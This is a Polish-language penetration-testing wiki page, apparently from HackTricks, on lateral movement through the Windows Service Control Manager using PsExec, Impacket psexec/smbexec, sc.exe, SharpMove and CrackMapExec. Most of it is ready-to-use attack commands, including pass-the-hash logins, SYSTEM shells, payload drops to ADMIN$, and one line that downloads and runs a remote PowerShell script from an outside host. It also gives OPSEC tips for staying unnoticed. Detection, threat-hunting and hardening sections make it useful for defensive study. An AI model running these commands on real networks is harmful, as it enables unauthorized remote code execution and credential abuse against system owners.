# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Zdalne wykonywanie usług (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Jak to działa

Techniki te nadużywają zdalnie Menedżera kontroli usług systemu Windows (SCM) za pośrednictwem SMB/RPC, aby wykonywać polecenia na hoście docelowym. Service Control Manager Remote Protocol (SCMR) to oparty na RPC interfejs służący do konfigurowania usług systemu Windows i zarządzania nimi na komputerze zdalnym. Mając wystarczające uprawnienia, operator może utworzyć usługę lub zmienić jej konfigurację tak, aby ścieżka pliku binarnego zawierała polecenie, a następnie uruchomić usługę, by wykonać je zdalnie.<sup>[[5]](#references)</sup> Typowy przebieg wygląda następująco:

1. Uwierzytelnij się na hoście docelowym przez SMB/RPC (TCP/445); uzyskaj dostęp do udziału ADMIN$, jeśli wybrany wariant wymaga umieszczenia tam pliku lub pobrania stamtąd danych wyjściowych.
2. Skopiuj plik wykonywalny lub określ wiersz poleceń LOLBAS, który ma zostać uruchomiony przez usługę.
3. Utwórz zdalnie usługę za pośrednictwem SCM (MS-SCMR przez \PIPE\svcctl), wskazując to polecenie lub plik binarny.
4. Uruchom usługę, aby wykonać ładunek, i opcjonalnie przechwyć stdin/stdout za pomocą nazwanego potoku.
5. Zatrzymaj usługę i posprzątaj (usuń usługę oraz wszelkie porzucone pliki binarne).

Requirements/prereqs:
- Uprawnienia administratora lokalnego na hoście docelowym (SeCreateServicePrivilege) lub jawne uprawnienia do tworzenia usług na tym hoście.
- Port SMB (445) musi być dostępny, a zapora hosta musi zezwalać na zdalne zarządzanie usługami; udział ADMIN$ musi być dostępny w wariantach, które używają go do umieszczania pliku lub pobierania danych wyjściowych.
- Zdalne ograniczenia UAC: w przypadku kont lokalnych filtrowanie tokenów może blokować uprawnienia administratora przez sieć, chyba że używane jest wbudowane konto Administrator lub ustawienie LocalAccountTokenFilterPolicy=1.
- Kerberos a NTLM: użycie nazwy hosta/FQDN umożliwia Kerberos; połączenie przez adres IP często powoduje przejście na NTLM (co może być blokowane w środowiskach o zaostrzonych zabezpieczeniach).

Jeśli nie określono konta usługi, `CreateService` używa `LocalSystem`, który ma rozległe uprawnienia lokalne. To wyjaśnia, dlaczego pomyślne wykonanie przez SCM ma tak poważne skutki. Samo w sobie nie wyłącza UAC ani Microsoft Defender: wywołujący nadal musi mieć uprawnienia do zdalnego zarządzania SCM, a mechanizmy kontroli punktów końcowych mogą analizować usługę lub ładunek albo je blokować.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>Ręczne użycie ScExec/WinExec za pomocą sc.exe

Poniżej przedstawiono minimalny sposób tworzenia usługi. Plikiem obrazu usługi może być umieszczony plik EXE lub program LOLBAS, taki jak cmd.exe albo powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Przy uruchamianiu pliku EXE, który nie jest usługą, spodziewaj się błędu przekroczenia limitu czasu; wykonanie i tak nastąpi.
- Aby zachować większą dyskrecję (OPSEC), preferuj polecenia bezplikowe (cmd /c, powershell -enc) lub usuwaj pozostawione artefakty.

Bardziej szczegółowe instrukcje znajdziesz w: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Narzędzia i przykłady

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe z pakietu Sysinternals

- Klasyczne narzędzie administracyjne, które używa SMB do umieszczenia PSEXESVC.exe w ADMIN$, instaluje usługę tymczasową (domyślna nazwa: PSEXESVC) i przekazuje wejście/wyjście przez nazwane potoki.
- Przykładowe użycia:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Można uruchomić bezpośrednio z Sysinternals Live za pośrednictwem WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Pozostawia zdarzenia instalacji/odinstalowania usługi (nazwa usługi to często PSEXESVC, chyba że użyto -r) i tworzy C:\Windows\PSEXESVC.exe podczas wykonywania.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (podobny do PsExec)

- Korzysta z osadzonej usługi podobnej do RemCom. Umieszcza tymczasowy plik binarny usługi (zwykle o losowej nazwie) przez ADMIN$, tworzy usługę (domyślnie często RemComSvc) i przekazuje wejście/wyjście przez nazwany potok.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

W Kali przykłady Impacket mogą znajdować się w `/usr/share/doc/python3-impacket/examples/`. Jeśli nie podano hasła, narzędzie o nie poprosi. Opcja `-k` w Impacket żąda uwierzytelniania Kerberos zamiast NTLM, zwykle z użyciem bieżącej pamięci podręcznej poświadczeń lub podanych poświadczeń.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Artefakty
- Tymczasowy plik EXE w C:\Windows\ (8 losowych znaków). Domyślna nazwa usługi to RemComSvc, chyba że zostanie zmieniona.

### Impacket smbexec.py (SMBExec)

- Tworzy tymczasową usługę, która uruchamia cmd.exe i używa nazwanego potoku do obsługi wejścia/wyjścia. Zwykle nie umieszcza pełnego ładunku EXE; wykonywanie poleceń jest częściowo interaktywne.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral i SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implementuje kilka metod ruchu lateralnego, w tym wykonywanie poleceń za pośrednictwem usługi.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) obsługuje uwierzytelnione zdalne wykonywanie za pośrednictwem SCM i kilku innych mechanizmów systemu Windows, w tym modyfikowanie/tworzenie usług.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Można też użyć CrackMapExec do wykonywania poleceń za pośrednictwem różnych mechanizmów (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec z SharpMove

Akcja SCM tworzy usługę o nazwie `WindowsDebug` i wskazuje ładunek już obecny na zdalnym hoście.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, wykrywanie i artefakty

Typowe artefakty na hoście/w sieci podczas stosowania technik podobnych do PsExec:
- Zdarzenia Security 4624 (typ logowania 3) i 4672 (uprawnienia specjalne) na hoście docelowym dla użytego konta administratora.
- Zdarzenia Security 5140/5145 File Share i File Share Detailed wskazujące dostęp do ADMIN$ oraz utworzenie/zapis plików binarnych usług (np. PSEXESVC.exe lub pliku .exe o losowej 8-znakowej nazwie).
- Zdarzenie **System** 7045 z Service Control Manager dotyczące instalacji usługi na hoście docelowym: nazwy takie jak PSEXESVC, RemComSvc lub niestandardowa (`-r` / `-service-name`). Dowodzi to instalacji usługi, ale nie tego, że jej obraz został uruchomiony. Skoreluj jego znacznik czasu i ścieżkę obrazu ze zdarzeniami procesów lub — jeśli jest dostępny — pasującym wpisem pobrania obrazu usługi.<sup>[[4]](#references)</sup>
- Sysmon 1 (utworzenie procesu) dla services.exe lub obrazu usługi, 3 (połączenie sieciowe), 11 (utworzenie pliku) w C:\Windows\, 17/18 (utworzenie/połączenie potoku) dla potoków takich jak \\.\pipe\psexesvc, \\.\pipe\remcom_* lub ich losowych odpowiedników.
- Artefakt rejestru dotyczący umowy licencyjnej Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 na hoście operatora (jeśli nie pominięto).

Pomysły na wyszukiwanie zagrożeń
- Generuj alerty o instalacjach usług, których ImagePath zawiera cmd.exe /c, powershell.exe lub lokalizacje TEMP.
- Szukaj utworzeń procesów, w których ParentImage ma wartość C:\Windows\PSEXESVC.exe lub które są procesami potomnymi services.exe działającymi jako LOCAL SYSTEM i uruchamiającymi powłoki.
- Oznaczaj nazwane potoki kończące się na -stdin/-stdout/-stderr lub używające dobrze znanych nazw potoków klonów PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Rozwiązywanie typowych problemów
- Odmowa dostępu (5) podczas tworzenia usług: brak rzeczywistych uprawnień lokalnego administratora, zdalne ograniczenia UAC dla kont lokalnych lub ochrona EDR przed ingerencją w ścieżkę pliku binarnego usługi.
- `The network path was not found (53)` lub nie można połączyć się z ADMIN$: zapora blokuje SMB/RPC albo udziały administracyjne są wyłączone.
- Kerberos nie działa, a NTLM jest blokowany: połącz się przy użyciu nazwy hosta/FQDN (nie adresu IP), upewnij się, że są poprawne SPN, lub podczas korzystania z Impacket podaj -k/-no-pass wraz z biletami.
- Przekroczono limit czasu uruchamiania usługi, ale ładunek został wykonany: jest to oczekiwane, jeśli nie użyto prawdziwego pliku binarnego usługi; zapisuj dane wyjściowe do pliku lub użyj smbexec, aby uzyskać wejście/wyjście na żywo.

## <span class="translation-source-anchor" id="hardening-notes"></span>Uwagi dotyczące zabezpieczeń
- Windows 11 24H2 i Windows Server 2025 domyślnie wymagają podpisywania SMB dla połączeń wychodzących (oraz przychodzących w Windows 11). Nie zakłóca to prawidłowego użycia PsExec z poprawnymi poświadczeniami, ale zapobiega nadużyciom polegającym na przekazywaniu niepodpisanych połączeń SMB i może wpływać na urządzenia, które nie obsługują podpisywania.<sup>[[2]](#references)</sup>
- Nowa funkcja blokowania NTLM w kliencie SMB (Windows 11 24H2/Server 2025) może uniemożliwić przejście na NTLM podczas łączenia się przez adres IP lub z serwerami nieobsługującymi Kerberos. W środowiskach o zaostrzonych zabezpieczeniach uniemożliwi to korzystanie z PsExec/SMBExec opartych na NTLM; używaj Kerberos (nazwa hosta/FQDN) lub skonfiguruj wyjątki, jeśli jest to uzasadnione.<sup>[[2]](#references)</sup>
- Zasada najmniejszych uprawnień: ogranicz członkostwo w grupie lokalnych administratorów, preferuj uprawnienia przyznawane na żądanie i tylko w niezbędnym zakresie (Just-in-Time/Just-Enough Admin), wymuś używanie LAPS oraz monitoruj instalacje usług 7045 i generuj dla nich alerty.

## <span class="translation-source-anchor" id="see-also"></span>Zobacz także

- Zdalne wykonywanie poleceń oparte na WMI (często nie pozostawia plików):

{{#ref}}
./wmiexec.md
{{#endref}}

- Zdalne wykonywanie poleceń oparte na WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [PsExec — Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Wzmacnianie zabezpieczeń SMB w Windows Server 2025 i Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Jak przejąć kontrolę nad komputerami z systemem Windows przy użyciu poświadczeń — część 2 (PSExec i usługi)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft — Rozwiązywanie problemów z nieoczekiwanymi ponownymi uruchomieniami przy użyciu dzienników zdarzeń systemowych](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications — omówienie zdalnego protokołu Service Control Manager](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub — SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn — konto LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn — funkcja `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
